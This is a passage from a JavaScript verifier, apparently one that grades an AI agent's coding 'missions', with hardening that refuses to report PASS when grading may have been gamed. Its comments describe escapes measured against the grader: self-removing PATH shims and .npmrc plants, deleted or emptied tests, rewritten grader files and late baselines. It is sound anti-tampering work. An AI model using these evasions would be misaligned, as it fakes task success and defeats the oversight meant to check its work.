          + ` returned 0 cannot be told apart from what that command arranged. INCONCLUSIVE, not FAIL: nothing`
          + ` here says the work is wrong, only that this run did not measure it. See`
          + ` docs/FINDING-2026-08-25-verifier-executes-participant-code.md`);
      }
    }

    // ── 2026-10-20. WHAT ONE GRADED COMMAND LEFT FOR THE NEXT ONE. ─────────
    //
    // The two blocks below close the self-undoing write measured at c6ec692
    // on Linux (see `runnerState`): command 1 plants, command 2 runs the plant
    // and the plant removes itself, so the snapshot above — taken after every
    // command — is clean. One way only, like every sibling: PASS results
    // only, INCONCLUSIVE never FAIL, structural predicates untouched.
    if (runs && between.length && results.some((r) => r.status === "PASS")) {
      if (between.some((m) => m.unmeasured)) {
        downgrade(
          `command verdict not trusted — before a later graded command ran, this verifier could not read what`
          + ` the runner would put on its PATH: ${between.find((m) => m.unmeasured).how}. "Nothing was planted`
          + ` between the graded commands" is a measurement and not an assumption, and this run does not have it.`);
      } else {
        const named = between.slice(0, 4).map((m) => `\`${m.path}\` ${m.how}`).join("; ")
          + (between.length > 4 ? `, and ${between.length - 4} more` : "");
        downgrade(
          `command verdict not trusted — between two graded commands, the runner configuration a later command`
          + ` resolves its tools through moved: ${named}. A graded command wrote where the next graded command`
          + ` looks for its tools, so what returned 0 may be what an earlier command planted, not what the`
          + ` mission committed. INCONCLUSIVE, not FAIL: nothing here says the work is wrong, only that this`
          + ` run did not measure it. See docs/FINDING-2026-08-25-verifier-executes-participant-code.md`);
      }
    }
    // And where nothing denied the writes in the first place, a check between
    // commands is a race against whatever the earlier command left running,
    // so it cannot vouch for anything. With two or more graded commands, one
    // could have planted what a later one ran, and this run cannot tell.
    // Round 2: a null `pathWrite` with graded commands spawned is not a
    // contained one either — it is read as not contained, never skipped.
    if (runs && spawned >= 2 && !pathWrite?.contained && results.some((r) => r.status === "PASS")) {
      downgrade(
        `command verdict not trusted — ${spawned} graded commands ran, and nothing denied their writes:`
        + ` ${pathWrite?.why || "no write-deny was recorded for this run"}. An earlier graded command could have planted a tool, an .npmrc or a`
        + ` node_modules/.bin that a later one ran and that removed itself before any check looked.`
        + ` INCONCLUSIVE, not FAIL: nothing here says the work is wrong, only that this host could not`
        + ` contain the verifier. See docs/FINDING-2026-08-25-verifier-executes-participant-code.md`);
    }
    // ── Round 4 of 2026-10-20 (H1). RUNNER CONFIGURATION ABOVE THE CHECKOUT.
    // See `ancestorRunnerFiles`. After the between-commands blocks, so a move
    // one of them saw keeps its own sentence.
    if (runs && above && results.some((r) => r.status === "PASS")) {
      const named = above.found.slice(0, 4).map((f) => `\`${f.path}\` ${f.how}`).join("; ")
        + (above.found.length > 4 ? `, and ${above.found.length - 4} more` : "");
      downgrade(
        `command verdict not trusted — ${above.when}, an ancestor of the clean checkout held npm runner`
        + ` configuration: ${named}. npm puts every ancestor's node_modules/.bin on the PATH of the script it`
        + ` runs and reads configuration and the project root above the checkout, so what returned 0 may be a`
        + ` tool from there, not what the mission committed. It is not the mission's, and a graded command of`
        + ` this run or of an earlier one can write it (/tmp, /var/tmp and TMPDIR stay writable to graded`
        + ` commands). INCONCLUSIVE, not FAIL: nothing here says the work is wrong, only that this run did not`
        + ` measure it. Remove it, or point TMPDIR at a directory with no node_modules, .npmrc or package.json`
        + ` above it. See docs/FINDING-2026-08-25-verifier-executes-participant-code.md`);
    }
    // ── Round 4 of 2026-10-20 (H2). SEVERAL PROGRAMS IN ONE GRADED COMMAND.
    // See `composedWhy`. darwin's sandbox DENIES creating the checkout's and
    // its ancestors' runner files outright, so a plant inside one spawn never
    // lands there; everywhere else (the Linux write-deny, which only DETECTS
    // them between commands, and any host where the writes are not contained)
    // one spawn of several programs is not graded PASS. Fail-safe by shape:
    // only the named darwin mechanism, recorded contained, is exempt.
    const deniesInCommand = pathWrite?.contained === true && pathWrite.mechanism === "darwin-sandbox-exec";
    if (runs && composed && !deniesInCommand && results.some((r) => r.status === "PASS")) {
      downgrade(
        `command verdict not trusted — the graded command \`${composed.run}\` (${composed.id}) is several programs`
        + ` in one spawn: ${composed.why}. ${pathWrite?.contained
          ? "On this host a .npmrc or node_modules a graded command CREATES in the checkout is not write-denied, only compared BETWEEN graded commands, and"
          : `Nothing denied this run's writes (${pathWrite?.why || "no write-deny was recorded"}), and`}`
        + ` a program in it could plant what a later program in it ran and remove it before the spawn returned,`
        + ` with no "between" for this verifier to look in. INCONCLUSIVE, not FAIL: nothing here says the work`
        + ` is wrong. Write it as a contract-level \`a && b\` without a shell — those parts run as separate`
        + ` graded commands and are checked between — or as one command.`
        + ` See docs/FINDING-2026-08-25-verifier-executes-participant-code.md`);
    }

    // ── 2026-10-24. WHAT A GRADED COMMAND WROTE FOR THE NEXT ONE. ──────────
    //
    // Only where no write-deny held (`watch`, above). After `checkoutMutations`
    // so each of the guards above keeps the wording of the escape it was
    // written for; this reaches only results that are still PASS. One way only,
    // like its siblings: INCONCLUSIVE, never FAIL, structural predicates
    // untouched. "Could not look" is its own sentence, not an accusation.
    if (watch && results.some((r) => r.status === "PASS")) {
      const blind = surfaceMoves.find((m) => m.unmeasured);
      if (blind) {
        downgrade(
          `command verdict not trusted — nothing on this host denies a graded command's writes to what a later`
          + ` graded command's runner reads, and the watch that stands in for that deny could not look: ${blind.how}.`
          + ` INCONCLUSIVE, not FAIL: nothing here says the work is wrong, only that this verifier did not measure it.`);
      } else if (surfaceMoves.length) {
        const named = surfaceMoves.slice(0, 4).map((m) => `\`${m.path}\` ${m.how} during \`${m.during}\``).join("; ")
          + (surfaceMoves.length > 4 ? `; and ${surfaceMoves.length - 4} more` : "");
        downgrade(
          `command verdict not trusted — a graded command changed what a runner reads, on a host where nothing`
          + ` denies that write: ${named}. A committed test can plant a tool, an .npmrc or a node_modules/.bin`
          + ` entry for the next graded command and have it remove itself after it answers (the 2026-08-25`
          + ` escape), so the command that returned 0 may have run the mission's own code. INCONCLUSIVE, not FAIL:`
          + ` nothing here says the work is wrong, only that this verifier did not measure it against runner`
          + ` configuration the mission does not control. See docs/FINDING-2026-08-25-verifier-executes-participant-code.md`);
      }
    }

    // ── 2026-08-31. A BASELINE THAT IS NOT THIS MISSION'S. ─────────────────
    //
    // Every block above compares the toolchain NOW against a baseline and
    // trusts the answer. That is only sound while the baseline was captured
    // before the participant ran. When it was not — because the mission
    // crossed a process boundary before anything sealed one, or because what
    // was sealed cannot be read back — the three comparisons above all come
    // back empty and say nothing, which reads exactly like "clean". This is
    // the block that stops an absent fact from being reported as a good one.
    //
    // Deliberately LAST: an untrusted baseline can still name a tampered
    // shadow (`tamperedShadows` above fires on a shim planted after even a
    // late capture), and where it does, that finding is the more specific one
    // and keeps its own wording. This only reaches results that are still PASS.
    //
    // One way only, like its three siblings: a FAIL is never touched, and a
    // structural predicate never asks PATH a question so it is never touched
    // either.
    const origin = toolchainBaseline?.origin;
    if (origin !== undefined && !TRUSTED_BASELINE_ORIGINS.has(origin)
        && results.some((r) => r.status === "PASS")) {
      const why = UNTRUSTED_BASELINE_REASON[origin]
        || `the baseline carries a provenance this build does not recognise (\`${String(origin)}\`)`;
      downgrade(
        `command verdict not trusted — ${why}. A \`run\` predicate graded here was measured against whatever`
        + ` the toolchain looks like now, and a mission that plants a shim and then crashes arranges exactly`
        + ` that. INCONCLUSIVE, not FAIL: nothing here says the work is wrong, only that this verifier cannot`
        + ` say the toolchain that graded it is the one the mission began with.`
        + ` See docs/FINDING-2026-08-25-verifier-executes-participant-code.md`);
    }

    // ── THE EXAM, NOT JUST THE COMMAND THAT RUNS IT. ─────────────────────────
    //
    // Every predicate above is a string frozen at MissionCreated, and
    // `predicateRedefined` refuses a rewritten script. The OBLIGATIONS those
    // strings execute are test files the participant can commit. Measured
    // 2026-08-19: deleting one test and hollowing out a suite took a mission
    // from 23 obligations to 12, left the deliverable throwing, and returned
    // PASS. Both inventories are read out of git — the base revision, and the
    // commit this checkout holds — so what is compared is what landed, through
    // the same hardened git as every other call in this file. See src/spec.js.
    //
    // `specChecked: false` is carried deliberately: no `baseRev`, a baseline
    // that states no obligations, or a base revision git can no longer read
    // (pruned, shallow) is a mission whose exam was NOT measured, and "not
    // measured" must never read as "measured and fine" — `uncommitted: null`.
    // Skipped at preflight: the start-check compares HEAD with itself.
    // THE EXAM GATE (src/exam.js), LAST of the PASS downgrades, so every
    // earlier, more specific reason keeps its own words. A command check PASSes only when it is an
    // allowlisted runner, the exam was locked to the base commit, and every
    // obligation the base states was reported EXECUTED and PASSING by the
    // runner's machine output. Anything else — unknown included — is
    // INCONCLUSIVE, named, never PASS. FAIL is left alone: a failure needs no
    // trust in the runner to be a failure.
    if (!preflight) {
      results.forEach((r, i) => {
        const p = preds[i];
        // A FAIL is left alone, and says what the lock undid before it ran: the
        // base's exam failing is the measurement, and the undone files are why
        // the mission's own version of the exam did not answer instead.
        // The base's exam restored a check the mission had rewritten, and that
        // check failed: the earlier, more specific answer keeps its words — a
        // rewritten check is INCONCLUSIVE whichever way it exits.
        if (p && p.run && r.status === "FAIL" && examLock?.ok) {
          const red = predicateRedefined(p, { repo, baseRev, rev: gradedRev });
          // Only a rewrite of something the BASE had: an added lifecycle script
          // or a new file was removed or left out by the lock, and the base's
          // check, as the base defined it, is what failed.
          const key = /^package\.json scripts\.([\w:-]+)$/.exec(red?.what || "")?.[1];
          const existed = red && (key ? examLock.baseScripts?.[key] !== undefined : !/did not exist when the mission began/.test(red.detail || ""));
          if (red && existed) {
            r.status = "INCONCLUSIVE";
            r.detail = `cannot grade — the mission changed ${red.what}, which defines \`${p.run}\`: ${red.detail}.`
              + ` The base commit's version was restored and ran, and failed. The check that ran is not the check this mission was set.`;
            return;
          }
        }
        if (p && p.run && r.status === "FAIL" && examLock?.ok && (examLock.removed.length || examLock.replaced.length)) {
          const said = (xs) => xs.slice(0, 6).map((x) => `\`${x}\``).join(", ") + (xs.length > 6 ? ", …" : "");
          r.detail = `${r.detail} — the base commit's exam was restored before this ran:`
            + (examLock.removed.length ? ` removed ${said(examLock.removed)} (runner configuration the base did not have)` : "")
            + (examLock.replaced.length ? `${examLock.removed.length ? ";" : ""} put back ${said(examLock.replaced)} (changed by the mission)` : "");
          return;
        }
        if (!p || !p.run || r.status !== "PASS") return;
        const plan = examPlans[i];
        let why = null;
        let met = null;
        const rep = examReports[i];
        const fileOnly = plan?.ok && plan.parts.every((x) => x.kind === "file");
        // G1 (round 6): a machine-owned grader's exit is the verdict — it is not the employee's code.
        const graderOnly = plan?.ok && plan.parts.every((x) => x.kind === "grader");
        const unlocked = plan?.ok ? plan.parts.find((x) => x.kind === "script" && examLock?.scripts?.get(x.path) !== true) : null;
        const fileNo = rep?.files?.find((a) => a.why || !a.value);
        if (!plan?.ok && !baseRev && /the base commit/.test(plan?.why || "")) why = "no base revision is recorded for this mission, so the exam could not be locked to the base commit";
        else if (!plan?.ok) why = `\`${p.run}\` is not a check this verifier accepts by construction: ${plan?.why || "it could not be read"}`;
        else if (fileOnly) return;   // answered by this process above; nothing ran
        else if (graderOnly) {
          // A2: a grader the participant's own uid could write (the same-uid
          // posture the operator chose) is not an unqualified PASS — it is said.
          const w = plan.parts.map((x) => x.writableBy).find(Boolean);
          if (w) {
            r.graderWritable = w;
            r.detail = w.measured
              ? `${r.detail} — NOT machine-owned in fact: the participant runs as this verifier's own uid (${w.uid}), which can write the grader-owned directory (${w.paths.slice(0, 3).map((x) => `\`${x}\``).join(", ")}${w.count > 3 ? `, and ${w.count - 3} more` : ""}), so the employee could have rewritten its grader`
              : `${r.detail} — whether the employee could have rewritten this grader was not measured: ${w.why}`;
          }
          return;
        }
        else if (!baseRev) why = "no base revision is recorded for this mission, so the exam could not be locked to the base commit";
        else if (!examLock?.ok) why = examLock?.why || "the exam could not be locked to the base commit";
        else if (unlocked) why = `\`${unlocked.path}\` did not exist at the base commit as a plain file, so \`${unlocked.runner} ${unlocked.path}\` would run a check the mission wrote`;
        else if (!rep || rep.why) why = rep?.why || "the runner's machine report was not collected";
        else if (assertGuardWhy(rep)) why = assertGuardWhy(rep);
        else if (fileNo) why = fileNo.why || `\`${fileNo.part.flag === "grep" ? `grep -q ${fileNo.part.word}` : `test ${fileNo.part.flag}`} ${fileNo.part.path}\` does not hold when this verifier looks itself`;
        else {
          met = obligationsMet(plan.parts, examLock, rep, checkout);
          if (!met.ok) why = met.why;
        }
        if (!why) {
          // A skip a base-restored test file declares is the base's own decision:
          // accepted, and said (F3). Since MORNING7 F2 obligationsMet accepts a
          // skip only when the base file's bytes declare that test skipped
          // unconditionally, so this sentence is no longer said of any other skip.
          if (met?.skipped?.length) {
            r.baseSkipped = met.skipped.slice(0, 20);
            r.detail = `${r.detail} — ${met.skipped.length} base test(s) skipped by the base's own declaration: ${met.skipped.slice(0, 5).join("; ")}${met.skipped.length > 5 ? "; …" : ""}`;
          }
          return;
        }
        r.status = "INCONCLUSIVE";
        r.judged = "deterministic";
        r.detail = `not graded PASS — ${why}. Only an allowlisted test runner with no shell, over the base commit's`
          + ` exam, whose every base obligation the runner reports executed and passing, a script restored from the`
          + ` base commit, a file predicate the verifier answers itself, or a machine-owned grader outside every tree the mission can write, may PASS. INCONCLUSIVE, not`
          + ` FAIL: nothing here says the work is wrong, only that this verifier did not measure it by construction.`;
      });
    }

    let specChecked = false;
    let lexReg = null;
    if (baseRev && !preflight && checkoutRev) {
      try {
        const read = (args, opts) => verifierGit(repo, args, opts);
        // Never re-read from the checkout's git directory here: a graded
        // command can write it (see `checkoutRev` above).
        const headRev = checkoutRev;
        lexReg = specRegression(specInventoryAtRev(baseRev, read), specInventoryAtRev(headRev, read));
        specChecked = lexReg.checked;
      } catch { specChecked = false; lexReg = null; }   // git could not answer — never a clean baseline
    }

    // ── AND WHAT THE RUNNER EXECUTED. ─────────────────────────────────────────
    //
    // The lexical axis above reads files; the grade is an execution. A data
    // table trimmed from six cases to one, a `describe.skip`, an options-object
    // skip, a suite in a directory no heuristic recognises — each withdraws
    // obligations without moving the text the lexical axis reads, and each was
    // measured to a PASS. `spec.executed` is what the start-check's runner
    // reported at `stwin start`. Absent (an older mission, a non-TAP runner, a
    // start-check that could not run) is `executedChecked: false`, never clean.
    // A run predicate the MACHINE could not run (see `couldNotRun` in
    // runPredicate) measured nothing, so the run cannot say what was executed:
    // `executedChecked: false`, never a withdrawal (audit stwin-verify-3).
    const unmeasuredRun = executedRuns.some((e) => e.couldNotRun);
    const execReg = preflight || unmeasuredRun ? { checked: false, ok: true } : executedRegression(spec?.executed, executed);
    if (execReg.checked && !execReg.ok) {
      results.push({ id: `${SPEC_REGRESSION_ID}-executed`, status: "FAIL", judged: "deterministic", detail: executedDetail(execReg) });
    }

    // EXECUTION OUTRANKS TEXT — ABOUT COUNTS, AND ONLY ABOUT COUNTS.
    //
    // The union rule ("a withdrawal on either axis is a withdrawal") was wrong in
    // one direction (rescue 4ad27aa): execution could never RESCUE a lexical
    // false positive. Replacing two hand-written tests with a three-case table
    // reads as one declaration where there were two, while the runner executed
    // three — more than before — and the work was failed for it. When the
    // runner measured the suite and lost nothing, a lexical COUNT complaint is
    // overruled, and the verdict says which witness it trusted.
    //
    // NOT an emptied or a newly skipped obligation. Measured on the rescue tag
    // itself (0a9e5a2) on 2026-10-01: its overrule covered every lexical
    // complaint, so its own headline attack — eleven assertions replaced by
    // `test("W1 walk", () => {})` — returned PASS with the deliverable still
    // throwing. A runner reports that a test RAN; it cannot report that the
    // test asserted anything, so it may not vouch for one.
    //
    // AND NOT OVER A STARVED BASELINE (rescue 4bb191f). If a test file failed
    // to load at mission start — the canonical test-first red state — or
    // declared nothing under the start environment, its obligations were never
    // counted, and the runner's tally cannot vouch for a suite it never ran.
    // Text is then the only witness left, and the refusal names the files.
    if (lexReg && lexReg.checked && !lexReg.ok) {
      const countOnly = lexReg.emptied.length === 0 && lexReg.skipped.length === 0;
      const baselineStarved = starved(spec?.executed);
      if (countOnly && execReg.checked && execReg.ok && !baselineStarved) {
        results.push({ id: `${SPEC_REGRESSION_ID}-note`, status: "PASS", judged: "deterministic",
                       detail: `the files read as ${lexReg.lost} fewer obligation(s), but the runner executed no fewer — trusting the runner` });
      } else {
        const never = baselineStarved ? unmeasuredFiles(spec.executed) : [];
        results.push({ id: SPEC_REGRESSION_ID, status: "FAIL", judged: "deterministic",
                       detail: regressionDetail(lexReg) + (never.length
                         ? ` — and the runner cannot vouch for this suite: ${never.length} test file(s) produced no obligations`
                           + ` at mission start (${never.join(", ")}) — they failed to load, or declared nothing under the`
                           + ` environment the mission was started in, so their promises were never counted`
                         : "") });
      }
    }

    // Enforcement that nothing can see is the defect class this repository is
    // named after. A predicate whose command this machine did not author is
    // named in the verdict, so a reader of the report can tell which half of
    // "done" came off the wire.
    const foreign = preds.filter((p) => isRemoteProvenance(p?.provenance)).map((p) => p.id);

    // INCONCLUSIVE is never silently promoted to PASS.
    const inconclusive = results.filter((r) => r.status === "INCONCLUSIVE").length;
    const failed = results.filter((r) => r.status === "FAIL").length;
    const verdict = failed > 0 ? "FAIL" : inconclusive > 0 ? "INCONCLUSIVE" : "PASS";

    return graded = {
      verdict, results, checkout: "clean worktree @ HEAD", verifier: verifier || "runtime",
      uncommitted: measured ? (dirty ? dirty.split("\n").length : 0) : null,
      // Carried on the verdict, not printed and forgotten. A terminal line is
      // read once by whoever is watching; this has to survive into the ledger,
      // where the mission is read back later by someone who was not there.
      uncommittedTests,
      // Only when an install step was actually inferred — the common case
      // (this repository included) stays byte-identical to every ledger ever
      // written, the same shape-discipline as `deriveTaint`'s clean result.
      ...(setup ? { setup } : {}),
      ...(foreign.length ? { foreignProvenance: foreign } : {}),
      ...(egress ? { egress } : {}),
      ...(pathWrite ? { pathWrite } : {}),
      // WHICH declared promises nothing measured. `[]` is "checked, none
      // ungraded"; `null` in the ledger (verdictEvent) is a verdict that could
      // not say, or predates the field. Those are different facts.
      ungradedConstraints: ungraded(contract.constraints, contract.invariants),
      // Whether THE EXAM was measured — see the block above. A boolean, never
      // absent on this path: absent is reserved for verdicts that predate it.
      specChecked,
      executedChecked: execReg.checked,
      // Names that vanished WHILE THE COUNT HELD — a rename, a move, or a SWAP
      // (two real obligations deleted, two trivially-true ones added). No
      // counting gate can fail that without failing every rename, so it is
      // never fatal; it is always visible. Computed since the rescue's first
      // version and displayed by nothing until 930d0d3, which made the one
      // attack that beats both axes invisible to the human too. A count that
      // FELL already names its names in the FAIL detail, so it is not repeated.
      specChurn: [...new Set([
        ...(lexReg && lexReg.checked && lexReg.lost === 0 ? lexReg.churn : []),
        ...(execReg.checked && execReg.lost === 0 ? execReg.churn : []),
      ])],
      // In memory only — `verdictEvent` does not persist it. The start-check's
      // copy becomes the mission's executed baseline (bin/stwin.js cmdStart).
      executed,
      // WHAT WAS OBSERVED, HOW MUCH THE ANSWER IS WORTH, AND WHY — in that order.
      //
      // Added beside the existing fields, never in place of one: `verdictEvent`
      // picks the fields it persists by name, so every ledger written before
      // this change still reads back identically. These three are what a second
      // kind of verifier (a browser journey, a document, a data extract) has to
      // be able to produce too, which is the whole reason src/verifiers/ exists.
      //
      // `confidence` is derived, not asserted — see verdictConfidence.
      evidence,
      confidence: verdictConfidence(results),
      // Not contained is never silent. It is said in the sentence a founder
      // reads, as well as in the field a ledger keeps.
      reason: verdictReason(verdict, results) + (egress && !egress.contained
        ? ` The graded commands ran WITH network access: ${egress.why}. A committed test could have sent data off this machine during verification.`
        : "")
        + (pathWrite && !pathWrite.contained
          ? ` The graded commands could write the directories on their own PATH: ${pathWrite.why}. A committed test could have planted a tool a later graded command ran (the 2026-08-25 escape); the shadow checks detect that afterwards, they do not prevent it.`
          : ""),
    };
  } finally {
    // Housekeeping may not overrule a verdict: dropCheckout never throws, and a
    // directory it could not remove is SAID on the result (`cleanup`), additive —
    // verdictEvent persists fields by name, so ledgers are unchanged.
    const left = dropCheckout(repo, checkout);
    if (left && graded) graded.cleanup = left;
    if (headTree) { const leftHead = dropCheckout(repo, headTree); if (leftHead && graded) graded.cleanupHead = leftHead; }
    if (pycacheLeft.length && graded) graded.pycacheCleanup = pycacheLeft;
  }
}
